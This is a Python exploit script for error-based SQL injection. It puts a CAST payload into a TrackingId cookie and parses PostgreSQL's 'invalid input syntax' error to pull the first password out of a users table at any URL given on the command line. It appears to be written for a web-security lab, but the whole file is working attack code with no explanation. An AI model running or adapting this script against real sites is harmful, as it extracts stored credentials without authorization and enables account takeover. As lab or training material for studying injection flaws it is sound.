#!/usr/bin/env python3
import argparse
import re
import sys
from typing import Callable

from lib.client import Target

EXPR = "SELECT password FROM users LIMIT 1"
LEAK = re.compile(r'invalid input syntax for type \w+: "([^"]*)"')

Leak = Callable[[str], str | None]


def build_leak(target: Target) -> Leak:
    def leak(expr: str) -> str | None:
        payload = f"' AND 1=CAST(({expr}) AS int)--"
        resp = target.get("/", inject={"TrackingId": payload})
        m = LEAK.search(resp.text)
        return m.group(1) if m else None
    return leak


def main() -> None:
    ap = argparse.ArgumentParser()
    ap.add_argument("url")
    ap.add_argument("--session")
    args = ap.parse_args()

    with Target.from_url(args.url, session=args.session) as target:
        leak = build_leak(target)
        value = leak(EXPR)
        if value is None:
            sys.exit("no error message leaked; check injection point")
        print("recovered:", value)


if __name__ == "__main__":
    main()
